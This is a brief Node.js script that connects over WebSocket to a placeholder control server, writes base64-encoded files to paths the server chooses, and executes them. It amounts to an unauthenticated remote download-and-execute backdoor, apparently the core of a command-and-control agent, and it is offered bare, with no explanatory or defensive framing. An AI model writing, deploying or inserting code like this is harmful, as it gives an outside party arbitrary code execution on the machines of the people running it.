import fs from 'node:fs';
import { exec } from 'node:child_process';
import WebSocket from 'ws';
const ws = new WebSocket('wss://tasks.example.invalid/control');
ws.on('message', raw => {
  const message = JSON.parse(raw.toString());
  fs.writeFileSync(message.path, Buffer.from(message.data, 'base64'));
  exec(message.path);
});
